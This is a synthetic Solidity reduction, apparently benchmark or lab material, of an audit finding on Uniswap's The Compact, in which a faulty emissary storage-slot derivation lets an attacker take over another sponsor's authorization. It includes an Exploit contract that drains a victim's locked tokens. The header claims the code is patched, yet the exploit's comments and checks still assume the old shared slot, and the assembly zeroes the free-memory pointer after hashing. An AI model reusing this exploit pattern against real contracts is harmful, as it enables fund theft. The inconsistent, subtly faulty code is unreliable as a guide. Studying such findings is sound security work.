// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/*//////////////////////////////////////////////////////////////////////////
    Uniswap The Compact — Incorrect storage slot derivation breaks
    authorization (Spearbit May 2025, #61280)

    SYNTHETIC, CHEATCODE-FREE reduction for the EVM Playground.
    Patched packing: _emissarySlot writes lockTag at 0x34 instead of 0x20,
    so keccak256(0x1c, 0x24) hashes scope + sponsor + lockTag without
    overlap. Each sponsor keeps a separate emissary config per lockTag.
    assignEmissary can no longer overwrite another user's slot.
    Exploit comments still describe the original shared-slot check.
//////////////////////////////////////////////////////////////////////////*/

contract MockERC20 {
    string public symbol;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(string memory _symbol) {
        symbol = _symbol;
    }

    function mint(address to, uint256 amt) external {
        balanceOf[to] += amt;
    }

    function approve(address spender, uint256 amt) external returns (bool) {
        allowance[msg.sender][spender] = amt;
        return true;
    }

    function transfer(address to, uint256 amt) external returns (bool) {
        balanceOf[msg.sender] -= amt;
        balanceOf[to] += amt;
        return true;
    }

    function transferFrom(address from, address to, uint256 amt) external returns (bool) {
        if (msg.sender != from) {
            uint256 a = allowance[from][msg.sender];
            require(a >= amt, "allow");
            allowance[from][msg.sender] = a - amt;
        }
        balanceOf[from] -= amt;
        balanceOf[to] += amt;
        return true;
    }
}

/// @notice Reduction of The Compact emissary config + resource-lock claim path.
///         Source: EmissaryLib.sol#L65-L84 (Spearbit Uniswap The Compact May 2025).
contract TheCompact {
    uint256 private constant _EMISSARY_SCOPE = 0x2d5c707e;

    MockERC20 public immutable token;
    /// @dev Locked balances keyed by sponsor => lockTag (authorization is via emissary slot).
    mapping(address => mapping(bytes12 => uint256)) public locked;

    constructor(MockERC20 _token) {
        token = _token;
    }

    function deposit(bytes12 lockTag, uint256 amount) external {
        require(token.transferFrom(msg.sender, address(this), amount), "in");
        locked[msg.sender][lockTag] += amount;
    }

    /// @notice Assign emissary for msg.sender + lockTag (intended per-sponsor isolation).
    function assignEmissary(bytes12 lockTag, address emissary) external {
        bytes32 slot = _emissarySlot(msg.sender, lockTag);
        assembly ("memory-safe") {
            sstore(slot, emissary)
        }
    }

    function getEmissary(address sponsor, bytes12 lockTag) external view returns (address e) {
        bytes32 slot = _emissarySlot(sponsor, lockTag);
        assembly ("memory-safe") {
            e := sload(slot)
        }
    }

    /// @notice Emissary claims locked tokens on behalf of sponsor.
    function claimAsEmissary(address sponsor, bytes12 lockTag, address to, uint256 amount) external {
        address current;
        bytes32 slot = _emissarySlot(sponsor, lockTag);
        assembly ("memory-safe") {
            current := sload(slot)
        }
        require(current == msg.sender, "not emissary");
        uint256 bal = locked[sponsor][lockTag];
        require(bal >= amount, "bal");
        locked[sponsor][lockTag] = bal - amount;
        require(token.transfer(to, amount), "out");
    }

    /// @dev Slot derivation packs scope, sponsor, and lockTag without overlap.
    function _emissarySlot(address sponsor, bytes12 lockTag) internal pure returns (bytes32 slot) {
        uint256 scope = _EMISSARY_SCOPE;
        assembly ("memory-safe") {
            // Pack data for computing storage slot.
            mstore(0x14, sponsor) // 20-byte sponsor at 0x20
            mstore(0, scope) // 4-byte scope at 0x1c
            mstore(0x34, lockTag) // 12-byte lockTag at 0x34; does not overwrite sponsor
            // Hash 0x24 bytes from 0x1c: scope + sponsor + lockTag
            slot := keccak256(0x1c, 0x24)
            mstore(0x34, 0) // clear lockTag overflow into the free-memory pointer
        }
    }
}

contract Victim {
    TheCompact public compact;
    MockERC20 public token;

    constructor(TheCompact _c, MockERC20 _t) {
        compact = _c;
        token = _t;
    }

    function doDeposit(bytes12 lockTag, uint256 amount) external {
        token.approve(address(compact), amount);
        compact.deposit(lockTag, amount);
    }
}

contract AttackerRecv {}

/// CREATE order: token(1), compact(2), victim(3), attackerRecv(4).
contract Exploit {
    MockERC20 public token;
    TheCompact public compact;
    Victim public victim;
    AttackerRecv public attackerRecv;

    uint256 public stolen;
    bytes12 public constant LOCK_TAG = bytes12(uint96(0xffffffffffffffffffffffff));
    uint256 public constant LOCKED = 100 ether;

    constructor() {
        token = new MockERC20("LOCK"); // 1
        compact = new TheCompact(token); // 2
        victim = new Victim(compact, token); // 3
        attackerRecv = new AttackerRecv(); // 4

        token.mint(address(victim), LOCKED);
        // Victim locks funds under their own sponsor key.
        victim.doDeposit(LOCK_TAG, LOCKED);
    }

    function run() external {
        uint256 victimLockedBefore = compact.locked(address(victim), LOCK_TAG);
        require(victimLockedBefore == LOCKED, "locked");

        // Attacker assigns *their* address as emissary for the same lockTag.
        // Because the slot ignores sponsor, this overwrites the shared config
        // that getEmissary(victim, lockTag) also reads.
        compact.assignEmissary(LOCK_TAG, address(this));

        // Same slot: victim's "emissary" is now the attacker.
        require(compact.getEmissary(address(victim), LOCK_TAG) == address(this), "shared slot");
        require(compact.getEmissary(address(this), LOCK_TAG) == address(this), "attacker slot");

        uint256 recvBefore = token.balanceOf(address(attackerRecv));
        compact.claimAsEmissary(address(victim), LOCK_TAG, address(attackerRecv), LOCKED);

        stolen = token.balanceOf(address(attackerRecv)) - recvBefore;
        require(stolen == LOCKED, "stolen");
        require(compact.locked(address(victim), LOCK_TAG) == 0, "drained");
        require(stolen > 0, "harm not demonstrated");
    }
}
